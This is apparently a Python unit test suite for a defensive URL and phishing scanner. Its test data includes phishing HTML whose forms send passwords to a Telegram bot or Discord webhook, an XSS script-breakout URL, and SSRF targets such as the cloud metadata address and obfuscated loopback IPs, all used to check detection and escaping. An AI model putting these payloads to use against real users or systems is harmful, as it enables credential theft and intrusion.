"""
Unit test suite for URL Scanner v2 features:
  - URLhaus (abuse.ch)
  - Google Safe Browsing
  - Redirect Analysis (open redirects, downgrades, hop inspection)
  - Phishing Detection (brand targeting, credential forms, exfiltration, kit signatures)
  - Typosquatting (Levenshtein, omission, substitution, insertion, combosquatting, bitsquatting)
  - Homoglyph & IDN Detection (Punycode, Cyrillic/Greek confusables, invisible characters, mixed scripts)
  - Certificate Transparency (crt.sh parsing, history, subdomains)
  - Scan History (SQLite storage, queries, search, export)
  - Threat Graph (entity modeling, ASCII rendering, DOT/HTML export)
"""
import json
import os
import tempfile
import unittest
import zipfile
from unittest.mock import MagicMock, patch

from benchmark import (
    compute_histogram_stats,
    compute_roc_auc_from_histograms,
    metrics_from_histograms,
    run_benchmark,
)
from dataset_loader import iter_dataset_records, normalize_label
from pipeline import run_offline_pipeline

from cert_transparency import _CT_CACHE, check_certificate_transparency
from history import (
    clear_history,
    export_history,
    format_history_table,
    get_scan,
    init_db,
    list_scans,
    save_scan,
    search_scans,
)
from homoglyph import detect_homoglyphs
from phishing_detector import analyze_phishing
from redirect_resolver import analyze_redirect_hops
from safe_browsing import check_safe_browsing
from ssrf_protection import is_private_or_reserved_ip, is_safe_url
from heuristics import score_heuristics
from threat_graph import (
    build_threat_graph,
    export_threat_graph_dot,
    export_threat_graph_html,
    format_threat_graph_ascii,
)
from typosquatting import detect_typosquatting
from url_parser import parse_url
from urlhaus import check_urlhaus
from whois_lookup import lookup_whois


class TestHomoglyphDetection(unittest.TestCase):
    def test_cyrillic_spoofing(self):
        # 'google.com' with Cyrillic 'о' (U+043E)
        domain = "g\u043e\u043egle.com"
        res = detect_homoglyphs(domain)
        self.assertTrue(res["has_homoglyphs"])
        self.assertTrue(res["is_mixed_script"])
        self.assertEqual(res["target_impersonated"], "google")
        self.assertGreaterEqual(len(res["confusable_chars"]), 2)
        self.assertIn("Cyrillic", res["scripts_present"])

    def test_clean_ascii_domain(self):
        res = detect_homoglyphs("https://google.com")
        self.assertFalse(res["has_homoglyphs"])
        self.assertFalse(res["is_mixed_script"])
        self.assertEqual(len(res["confusable_chars"]), 0)

    def test_invisible_characters(self):
        # Domain with zero-width space
        domain = "pay\u200bpal.com"
        res = detect_homoglyphs(domain)
        self.assertTrue(res["has_homoglyphs"])
        self.assertEqual(len(res["invisible_chars"]), 1)
        self.assertIn("Zero Width Space", res["invisible_chars"][0]["name"])


class TestTyposquattingDetection(unittest.TestCase):
    def test_omission_typo(self):
        res = detect_typosquatting("gogle.com")
        self.assertTrue(res["is_typosquat"])
        self.assertEqual(res["matched_brand"], "google")
        self.assertEqual(res["technique"], "omission")

    def test_transposition_typo(self):
        res = detect_typosquatting("googel.com")
        self.assertTrue(res["is_typosquat"])
        self.assertEqual(res["matched_brand"], "google")
        self.assertEqual(res["technique"], "transposition")

    def test_substitution_typo(self):
        # 'o' next to 'p' on QWERTY
        res = detect_typosquatting("payoal.com")
        self.assertTrue(res["is_typosquat"])
        self.assertEqual(res["matched_brand"], "paypal")
        self.assertEqual(res["technique"], "qwerty_substitution")

    def test_insertion_typo(self):
        res = detect_typosquatting("paypaal.com")
        self.assertTrue(res["is_typosquat"])
        self.assertEqual(res["matched_brand"], "paypal")
        self.assertEqual(res["technique"], "insertion")

    def test_combosquatting(self):
        res = detect_typosquatting("paypal-security.com")
        self.assertTrue(res["is_typosquat"])
        self.assertEqual(res["matched_brand"], "paypal")
        self.assertEqual(res["technique"], "combosquatting")

    def test_official_domain_not_flagged(self):
        res = detect_typosquatting("google.com", registered_domain="google.com")
        self.assertFalse(res["is_typosquat"])
        self.assertIsNone(res["matched_brand"])

    def test_cross_brand_official_and_dictionary_words_not_flagged(self):
        # citibank.com must not false-positive as icicibank edit-distance-2
        res_citi = detect_typosquatting("citibank.com", registered_domain="citibank.com")
        self.assertFalse(res_citi["is_typosquat"])

        # Common English word 'finance' must not false-positive as 'binance' bitsquatting
        res_fin = detect_typosquatting("finance.gov.au", registered_domain="finance.gov.au")
        self.assertFalse(res_fin["is_typosquat"])

        # 'telegraph.co.uk' must not false-positive as 'telegram'
        res_tel = detect_typosquatting("telegraph.co.uk", registered_domain="telegraph.co.uk")
        self.assertFalse(res_tel["is_typosquat"])


class TestRedirectAnalysis(unittest.TestCase):
    def test_protocol_downgrade(self):
        hops = [
            {"hop": 0, "url": "https://secure-gate.com/login", "domain": "secure-gate.com", "scheme": "https"},
            {"hop": 1, "url": "http://insecure-target.com/page", "domain": "insecure-target.com", "scheme": "http"},
        ]
        res = analyze_redirect_hops(hops, hops[0]["url"], hops[1]["url"])
        self.assertTrue(res["protocol_downgrade"])
        self.assertGreaterEqual(res["risk_score"], 25)

    def test_open_redirect_detection(self):
        hops = [
            {"hop": 0, "url": "https://trusted.com/auth?redirect_to=http://evil-phish.com", "domain": "trusted.com", "scheme": "https"},
            {"hop": 1, "url": "http://evil-phish.com", "domain": "evil-phish.com", "scheme": "http"},
        ]
        res = analyze_redirect_hops(hops, hops[0]["url"], hops[1]["url"])
        self.assertTrue(res["open_redirect_suspect"])
        self.assertEqual(res["open_redirect_param"], "redirect_to")


class TestPhishingDetector(unittest.TestCase):
    def test_phishing_kit_and_telegram_exfil(self):
        parsed = parse_url("http://login.paypal.verify-account.xyz/index.php")
        html_sample = """
        <html><head><title>PayPal Login</title></head>
        <body>
          <h2>Account Suspended - Action Required</h2>
          <form action="https://api.telegram.org/bot98765:token/sendMessage" method="POST">
            <input type="text" name="email">
            <input type="password" name="pass">
            <button>Login</button>
          </form>
        </body></html>
        """
        res = analyze_phishing(parsed, html_body=html_sample)
        self.assertTrue(res["is_phishing"])
        self.assertTrue(res["phishing_kit_detected"])
        self.assertEqual(res["targeted_brand"], "paypal")
        self.assertGreaterEqual(len(res["exfiltration_endpoints"]), 1)
        self.assertEqual(res["confidence"], "High")

    def test_clean_page(self):
        parsed = parse_url("https://example.com")
        html_sample = "<html><head><title>Example Domain</title></head><body>Hello World</body></html>"
        res = analyze_phishing(parsed, html_body=html_sample)
        self.assertFalse(res["is_phishing"])
        self.assertIsNone(res["targeted_brand"])

    def test_benign_login_with_meta_and_apple_tags_not_false_flagged(self):
        parsed = parse_url("https://www.jpmorgan.com/login")
        html_sample = """
        <html>
          <head>
            <meta charset="utf-8">
            <meta name="viewport" content="width=device-width, initial-scale=1">
            <link rel="apple-touch-icon" href="/icon.png">
            <script src="https://www.googletagmanager.com/gtag/js?id=G-123"></script>
            <title>JPMorgan Chase - Sign In</title>
          </head>
          <body>
            <form action="/auth" method="POST">
              <input type="password" name="pw">
            </form>
            <footer>Follow us on Facebook or Sign in with Google</footer>
          </body>
        </html>
        """
        res = analyze_phishing(parsed, html_body=html_sample)
        self.assertIsNone(res["targeted_brand"])
        self.assertFalse(res["is_phishing"])


class TestURLhaus(unittest.TestCase):
    @patch("requests.post")
    def test_urlhaus_positive_match(self, mock_post):
        mock_resp = MagicMock()
        mock_resp.status_code = 200
        mock_resp.json.return_value = {
            "query_status": "ok",
            "url_status": "online",
            "threat": "malware_download",
            "tags": ["elf", "mozi"],
            "reporter": "threat_hunter",
            "date_added": "2026-11-01 10:00:00",
        }
        mock_post.return_value = mock_resp

        res = check_urlhaus("http://malware.example/bin.sh")
        self.assertTrue(res["listed"])
        self.assertEqual(res["threat"], "malware_download")
        self.assertIn("mozi", res["tags"])
        self.assertEqual(res["url_status"], "online")


class TestSafeBrowsing(unittest.TestCase):
    def test_missing_api_key(self):
        with patch.dict(os.environ, {"SAFE_BROWSING_API_KEY": ""}, clear=True):
            res = check_safe_browsing("http://example.com")
            self.assertTrue(res["skipped"])
            self.assertFalse(res["matched"])

    @patch("requests.post")
    def test_safe_browsing_match(self, mock_post):
        with patch.dict(os.environ, {"SAFE_BROWSING_API_KEY": "dummy_key"}):
            mock_resp = MagicMock()
            mock_resp.status_code = 200
            mock_resp.json.return_value = {
                "matches": [
                    {
                        "threatType": "SOCIAL_ENGINEERING",
                        "platformType": "ANY_PLATFORM",
                        "threat": {"url": "http://evil.com"},
                    }
                ]
            }
            mock_post.return_value = mock_resp

            res = check_safe_browsing("http://evil.com")
            self.assertTrue(res["matched"])
            self.assertIn("SOCIAL_ENGINEERING", res["threat_types"])

            # Verify API key is sent in X-Goog-Api-Key header, never in URL query string
            call_args = mock_post.call_args
            called_url = call_args.args[0] if call_args.args else call_args.kwargs.get("url", "")
            self.assertNotIn("dummy_key", called_url)
            self.assertEqual(call_args.kwargs["headers"].get("X-Goog-Api-Key"), "dummy_key")

    @patch("requests.post")
    def test_safe_browsing_exception_never_leaks_key(self, mock_post):
        import requests as req_lib
        fake_secret = "AIzaSyDummySecretKey1234567890ABCDEFG"
        with patch.dict(os.environ, {"SAFE_BROWSING_API_KEY": fake_secret}):
            mock_post.side_effect = req_lib.exceptions.RequestException(
                f"Failed calling https://safebrowsing.googleapis.com/v4/threatMatches:find?key={fake_secret}"
            )
            res = check_safe_browsing("http://example.com")
            self.assertNotIn(fake_secret, res.get("error") or "")


class TestCertificateTransparency(unittest.TestCase):
    def setUp(self):
        _CT_CACHE.clear()

    @patch("requests.get")
    def test_ct_log_parsing(self, mock_get):
        mock_resp = MagicMock()
        mock_resp.status_code = 200
        mock_resp.json.return_value = [
            {
                "not_before": "2024-01-01T00:00:00",
                "issuer_name": 'C=US, O="Let\'s Encrypt", CN=R3',
                "name_value": "api.example.com\n*.example.com",
            },
            {
                "not_before": "2025-06-01T00:00:00",
                "issuer_name": 'C=US, O="DigiCert Inc", CN=DigiCert Global CA',
                "name_value": "admin.example.com",
            },
        ]
        mock_get.return_value = mock_resp

        res = check_certificate_transparency("example.com")
        self.assertEqual(res["total_certs"], 2)
        self.assertGreaterEqual(len(res["discovered_subdomains"]), 2)
        self.assertEqual(res["wildcard_count"], 1)

    @patch("requests.get")
    def test_ct_timeout_falls_back_to_certspotter(self, mock_get):
        import requests as req_lib

        cs_resp = MagicMock()
        cs_resp.status_code = 200
        cs_resp.json.return_value = [
            {
                "not_before": "2020-05-01T00:00:00Z",
                "issuer": {"friendly_name": "Let's Encrypt", "name": "C=US, O=Let's Encrypt"},
                "dns_names": ["sub.fallback-test.com", "*.fallback-test.com"],
            }
        ]
        mock_get.side_effect = [req_lib.exceptions.Timeout("timed out"), cs_resp]

        res = check_certificate_transparency("fallback-test.com")
        self.assertIsNone(res["error"])
        self.assertEqual(res["source"], "certspotter")
        self.assertEqual(res["total_certs"], 1)
        self.assertIn("sub.fallback-test.com", res["discovered_subdomains"])
        self.assertIn("Let's Encrypt", res["unique_issuers"])


class TestScanHistory(unittest.TestCase):
    def setUp(self):
        self.fd, self.temp_db = tempfile.mkstemp(suffix=".db")
        os.close(self.fd)
        init_db(self.temp_db)

    def tearDown(self):
        if os.path.exists(self.temp_db):
            os.remove(self.temp_db)

    def test_history_lifecycle(self):
        sample = {
            "input_url": "http://fake-paypal.com",
            "parsed": {"original_url": "http://fake-paypal.com", "registered_domain": "fake-paypal.com", "hostname": "fake-paypal.com"},
            "risk": {"score": 75, "verdict": "High Risk"},
            "dns": {"A": ["1.2.3.4"]},
            "phishing": {"is_phishing": True, "targeted_brand": "paypal"},
        }
        sid = save_scan(sample, db_path=self.temp_db)
        self.assertGreater(sid, 0)

        scans = list_scans(db_path=self.temp_db)
        self.assertEqual(len(scans), 1)
        self.assertEqual(scans[0]["risk_score"], 75)
        self.assertEqual(scans[0]["domain"], "fake-paypal.com")

        rec = get_scan(sid, db_path=self.temp_db)
        self.assertIsNotNone(rec)
        self.assertEqual(rec["data"]["risk"]["score"], 75)

        search_results = search_scans("fake-paypal", db_path=self.temp_db)
        self.assertEqual(len(search_results), 1)

        # Export test
        export_file = self.temp_db + ".json"
        export_count = export_history(export_file, fmt="json", db_path=self.temp_db)
        self.assertEqual(export_count, 1)
        if os.path.exists(export_file):
            os.remove(export_file)

        cleared = clear_history(db_path=self.temp_db)
        self.assertEqual(cleared, 1)
        self.assertEqual(len(list_scans(db_path=self.temp_db)), 0)

    def test_auto_save_and_clear_scans_json(self):
        fd, temp_json = tempfile.mkstemp(suffix=".json")
        os.close(fd)
        sample = {
            "input_url": "https://paypaal.com/login",
            "parsed": {"original_url": "https://paypaal.com/login", "registered_domain": "paypaal.com", "hostname": "paypaal.com"},
            "risk": {
                "score": 65,
                "verdict": "Medium Risk",
                "reasons": ["Typosquatting detected: insertion typo of paypal"],
                "notes": [],
            },
            "dns": {"A": ["203.0.113.10"]},
            "typosquatting": {"is_typosquat": True, "matched_brand": "paypal"},
        }
        try:
            sid = save_scan(sample, db_path=self.temp_db, json_path=temp_json)
            self.assertGreater(sid, 0)
            with open(temp_json, "r", encoding="utf-8") as f:
                saved = json.load(f)
            self.assertEqual(len(saved), 1)
            self.assertEqual(saved[0]["id"], sid)
            self.assertEqual(saved[0]["input_url"], "https://paypaal.com/login")
            self.assertEqual(saved[0]["risk_score"], 65)
            self.assertEqual(saved[0]["verdict"], "Medium Risk")
            self.assertIn("Typosquat (paypal)", saved[0]["threats"])
            self.assertEqual(saved[0]["reasons"], ["Typosquatting detected: insertion typo of paypal"])
            self.assertEqual(saved[0]["results"]["typosquatting"]["matched_brand"], "paypal")

            cleared = clear_history(db_path=self.temp_db, json_path=temp_json)
            self.assertEqual(cleared, 1)
            with open(temp_json, "r", encoding="utf-8") as f:
                after_clear = json.load(f)
            self.assertEqual(after_clear, [])
        finally:
            if os.path.exists(temp_json):
                os.remove(temp_json)


class TestThreatGraph(unittest.TestCase):
    def test_threat_graph_building(self):
        sample_scan = {
            "input_url": "http://short.ly/xyz",
            "redirect": {
                "was_redirected": True,
                "redirect_chain": ["http://short.ly/xyz", "http://login.paypal.verify.xyz"],
                "analysis": {"protocol_downgrade": False, "hops": []},
            },
            "parsed": {
                "original_url": "http://login.paypal.verify.xyz",
                "hostname": "login.paypal.verify.xyz",
                "registered_domain": "verify.xyz",
            },
            "dns": {"A": ["203.0.113.5"], "NS": ["ns1.host.com"]},
            "tls": {"valid": True, "issuer": {"organizationName": "Let's Encrypt"}, "not_after": "2026-12-31"},
            "phishing": {"is_phishing": True, "targeted_brand": "paypal", "phishing_kit_detected": True, "exfiltration_endpoints": ["https://api.telegram.org/bot1/send"]},
            "urlhaus": {"listed": True, "threat": "malware_download", "tags": ["mozi"]},
        }
        graph = build_threat_graph(sample_scan)
        self.assertGreaterEqual(graph["entity_count"], 8)
        self.assertGreaterEqual(graph["relationship_count"], 7)

        # ASCII tree test
        ascii_text = format_threat_graph_ascii(graph, use_color=False)
        self.assertIn("THREAT RELATIONSHIP GRAPH", ascii_text)
        self.assertIn("Target Brand: PAYPAL", ascii_text)
        self.assertIn("URLhaus: malware_download", ascii_text)

        # DOT export test
        dot_text = export_threat_graph_dot(graph)
        self.assertIn("digraph ThreatGraph", dot_text)

        # HTML export test
        with tempfile.NamedTemporaryFile(suffix=".html", delete=False) as f:
            html_path = f.name
        try:
            export_threat_graph_html(graph, html_path)
            self.assertTrue(os.path.exists(html_path))
            with open(html_path, "r", encoding="utf-8") as f:
                content = f.read()
            self.assertIn("Threat Relationship Graph", content)
            self.assertIn("canvas", content)
        finally:
            if os.path.exists(html_path):
                os.remove(html_path)


class TestSSRFProtection(unittest.TestCase):
    def test_private_and_loopback_ips(self):
        self.assertTrue(is_private_or_reserved_ip("127.0.0.1"))
        self.assertTrue(is_private_or_reserved_ip("10.0.0.1"))
        self.assertTrue(is_private_or_reserved_ip("172.16.0.1"))
        self.assertTrue(is_private_or_reserved_ip("192.168.1.1"))
        self.assertTrue(is_private_or_reserved_ip("169.254.169.254"))
        self.assertTrue(is_private_or_reserved_ip("::1"))
        self.assertFalse(is_private_or_reserved_ip("8.8.8.8"))
        self.assertFalse(is_private_or_reserved_ip("1.1.1.1"))

    def test_is_safe_url_blocks_internal_destinations(self):
        safe, reason = is_safe_url("http://127.0.0.1:8080/admin")
        self.assertFalse(safe)
        self.assertIn("prohibited", reason.lower())

        safe, reason = is_safe_url("http://169.254.169.254/latest/meta-data/")
        self.assertFalse(safe)
        self.assertIn("prohibited", reason.lower())

        safe, reason = is_safe_url("http://localhost:5000/")
        self.assertFalse(safe)
        self.assertIn("prohibited", reason.lower())

        # Obfuscated Dword 2130706433 == 127.0.0.1
        safe, reason = is_safe_url("http://2130706433/")
        self.assertFalse(safe)

        # Hex 0x7f000001 == 127.0.0.1
        safe, reason = is_safe_url("http://0x7f000001/")
        self.assertFalse(safe)


class TestHeuristicsObfuscatedIP(unittest.TestCase):
    def test_dword_ip_heuristics(self):
        parsed = parse_url("http://2130706433/login")
        res = score_heuristics(parsed)
        self.assertTrue(any("obfuscated IP" in f for f in res["flags"]))
        self.assertGreaterEqual(res["score"], 35)

    def test_hex_ip_heuristics(self):
        parsed = parse_url("http://0x7f000001/verify")
        res = score_heuristics(parsed)
        self.assertTrue(any("obfuscated IP" in f for f in res["flags"]))
        self.assertGreaterEqual(res["score"], 35)

    def test_standard_ip_heuristics(self):
        parsed = parse_url("http://93.184.216.34/index.html")
        res = score_heuristics(parsed)
        self.assertTrue(any("raw IP address" in f for f in res["flags"]))
        self.assertFalse(any("obfuscated IP" in f for f in res["flags"]))

    def test_extended_free_hosting_and_blogspot_cctlds(self):
        for test_url in (
            "https://trezor-suitte.blogspot.pt/",
            "https://att-109458.weeblysite.com/",
            "https://pub-1234.r2.dev/login.html",
        ):
            parsed = parse_url(test_url)
            res = score_heuristics(parsed)
            self.assertGreaterEqual(res["direct_score"], 10)
            self.assertTrue(any("free/shared hosting" in f for f in res["flags"]))


class TestThreatGraphDOMSecurity(unittest.TestCase):
    def test_html_export_escapes_script_breakouts(self):
        malicious_scan = {
            "input_url": "http://evil.com/</script><script>alert(1)</script>",
            "parsed": {
                "original_url": "http://evil.com/</script><script>alert(1)</script>",
                "hostname": "evil.com",
                "registered_domain": "evil.com",
            },
            "redirect": {"was_redirected": False},
            "dns": {},
            "tls": {},
            "phishing": {"is_phishing": False},
        }
        graph = build_threat_graph(malicious_scan)
        with tempfile.NamedTemporaryFile(suffix=".html", delete=False) as f:
            html_path = f.name
        try:
            export_threat_graph_html(graph, html_path)
            with open(html_path, "r", encoding="utf-8") as f:
                content = f.read()
            # Must NOT contain raw unescaped closing script tag inside the JSON block
            self.assertNotIn("</script><script>alert(1)</script>", content)
            self.assertIn("<\\/script>", content)
        finally:
            if os.path.exists(html_path):
                os.remove(html_path)


class TestDatasetLoader(unittest.TestCase):
    def test_phiusiil_inverted_labels_and_features(self):
        # PhiUSIIL raw CSV uses 1 = legitimate, 0 = phishing
        self.assertEqual(normalize_label("1", "phiusiil"), (0, "benign"))
        self.assertEqual(normalize_label("0", "phiusiil"), (1, "phishing"))

        fd, csv_path = tempfile.mkstemp(suffix=".csv")
        os.close(fd)
        try:
            with open(csv_path, "w", encoding="utf-8") as f:
                f.write("URL,Domain,TLD,URLLength,IsDomainIP,IsHTTPS,NoOfSubDomain,HasObfuscation,label\n")
                f.write("https://www.wikipedia.org,www.wikipedia.org,org,25,0,1,1,0,1\n")
                f.write("http://login.paypal-verify.xyz/auth,login.paypal-verify.xyz,xyz,36,0,0,1,0,0\n")

            recs = list(iter_dataset_records("phiusiil", file_path=csv_path))
            self.assertEqual(len(recs), 2)
            self.assertEqual(recs[0].label, 0)
            self.assertEqual(recs[0].category, "benign")
            self.assertEqual(recs[0].features["is_https"], 1)
            self.assertEqual(recs[1].label, 1)
            self.assertEqual(recs[1].category, "phishing")
            self.assertEqual(recs[1].features["is_https"], 0)
        finally:
            if os.path.exists(csv_path):
                os.remove(csv_path)

    def test_kaggle_malicious_and_zip_streaming(self):
        fd, zip_path = tempfile.mkstemp(suffix=".zip")
        os.close(fd)
        try:
            with zipfile.ZipFile(zip_path, "w") as zf:
                zf.writestr(
                    "malicious_phish.csv",
                    "url,type\nhttps://google.com,benign\nhttp://evil.xyz/login,phishing\nhttp://bad.top/bin.exe,malware\nhttp://hacked.org/index,defacement\n",
                )
            recs = list(iter_dataset_records("kaggle_malicious", file_path=zip_path))
            self.assertEqual(len(recs), 4)
            self.assertEqual([(r.label, r.category) for r in recs], [(0, "benign"), (1, "phishing"), (1, "malware"), (1, "defacement")])
        finally:
            if os.path.exists(zip_path):
                os.remove(zip_path)

    def test_phishtank_raw_export_schema(self):
        fd, csv_path = tempfile.mkstemp(suffix=".csv")
        os.close(fd)
        try:
            with open(csv_path, "w", encoding="utf-8") as f:
                f.write("phish_id,url,verified,online,target\n")
                f.write("1001,http://paypal-secure-update.xyz/login,yes,yes,PayPal\n")
                f.write("1002,https://micros0ft-auth.tk/verify,yes,no,Microsoft\n")

            recs = list(iter_dataset_records("phishtank", file_path=csv_path))
            self.assertEqual(len(recs), 2)
            self.assertTrue(all(r.label == 1 for r in recs))
            self.assertEqual(recs[0].target, "PayPal")
            self.assertEqual(recs[1].target, "Microsoft")
        finally:
            if os.path.exists(csv_path):
                os.remove(csv_path)


class TestOfflinePipelineAndBenchmark(unittest.TestCase):
    def test_offline_pipeline_with_phreshphish_html(self):
        html_payload = (
            "<html><head><title>PayPal Sign In</title></head>"
            "<body><form action='https://api.telegram.org/bot999/sendMessage' method='POST'>"
            "<input type='password' name='pw'></form></body></html>"
        )
        res = run_offline_pipeline("http://account-verify.xyz/signin", html_body=html_payload)
        self.assertTrue(res["offline"])
        self.assertGreaterEqual(res["risk"]["score"], 75)
        self.assertEqual(res["phishing"]["targeted_brand"], "paypal")

    def test_histogram_metrics_and_roc_auc(self):
        pos_hist = [0] * 101
        neg_hist = [0] * 101
        pos_hist[80] = 4
        neg_hist[10] = 4

        m40 = metrics_from_histograms(pos_hist, neg_hist, 40)
        self.assertEqual(m40["tp"], 4)
        self.assertEqual(m40["tn"], 4)
        self.assertEqual(m40["accuracy"], 1.0)
        self.assertEqual(m40["f1"], 1.0)
        self.assertEqual(compute_roc_auc_from_histograms(pos_hist, neg_hist), 1.0)

        # Single-class guard (like PhishTank)
        empty_neg = [0] * 101
        self.assertIsNone(compute_roc_auc_from_histograms(pos_hist, empty_neg))
        m_single = metrics_from_histograms(pos_hist, empty_neg, 40)
        self.assertIsNone(m_single["fpr"])
        self.assertEqual(m_single["recall"], 1.0)

        stats = compute_histogram_stats(pos_hist)
        self.assertEqual(stats["median"], 80)

    def test_end_to_end_benchmark_runner_phreshphish_jsonl(self):
        fd, jl_path = tempfile.mkstemp(suffix=".jsonl")
        os.close(fd)
        rows = [
            {
                "url": "http://login.paypal-verify.xyz/auth",
                "label": "phish",
                "target": "PayPal",
                "html": "<form action='https://discord.com/api/webhooks/1/x'><input type='password'></form>",
            },
            {
                "url": "http://g\u043e\u043egle-security.tk/login",
                "label": "phish",
                "target": "Google",
                "html": "<html><title>Google Security Alert</title></html>",
            },
            {
                "url": "https://www.wikipedia.org/wiki/Python",
                "label": "benign",
                "target": None,
                "html": "<html><title>Wikipedia</title><body>Encyclopedia</body></html>",
            },
        ]
        try:
            with open(jl_path, "w", encoding="utf-8") as f:
                for r in rows:
                    f.write(json.dumps(r) + "\n")

            rep = run_benchmark(
                dataset_key="phreshphish",
                file_path=jl_path,
                workers=1,
                include_html=True,
                threshold=40,
                save_report=False,
                quiet=True,
            )
            self.assertEqual(rep["dataset"]["total_evaluated"], 3)
            self.assertEqual(rep["dataset"]["threat_samples"], 2)
            self.assertEqual(rep["dataset"]["benign_samples"], 1)
            self.assertEqual(rep["classification"]["at_active_threshold"]["tp"], 2)
            self.assertEqual(rep["classification"]["at_active_threshold"]["tn"], 1)
            self.assertEqual(rep["classification"]["roc_auc"], 1.0)
            self.assertEqual(rep["detailing"]["brand_attribution"]["exact_or_partial_brand_match"], 2)
        finally:
            if os.path.exists(jl_path):
                os.remove(jl_path)


class TestWhoisAndRdapFallback(unittest.TestCase):
    @patch("requests.get")
    @patch("whois.whois")
    def test_whois_timeout_falls_back_to_rdap(self, mock_whois, mock_get):
        mock_whois.side_effect = TimeoutError("timed out")
        mock_resp = MagicMock()
        mock_resp.status_code = 200
        mock_resp.json.return_value = {
            "events": [
                {"eventAction": "registration", "eventDate": "2017-11-20T10:26:02.0Z"},
                {"eventAction": "expiration", "eventDate": "2027-11-20T23:59:59.0Z"},
            ],
            "entities": [
                {
                    "roles": ["registrar"],
                    "vcardArray": ["vcard", [["fn", {}, "text", "CRONON GmbH"]]],
                }
            ],
            "nameservers": [{"ldhName": "NS1.EXAMPLE.SHOP"}],
        }
        mock_get.return_value = mock_resp

        res = lookup_whois("owasp-juice.shop")
        self.assertEqual(res.get("source"), "rdap")
        self.assertEqual(res.get("registrar"), "CRONON GmbH")
        self.assertIsNotNone(res.get("creation_date"))
        self.assertGreater(res.get("age_days"), 1000)
        self.assertEqual(res.get("name_servers"), ["ns1.example.shop"])


if __name__ == "__main__":
    unittest.main()

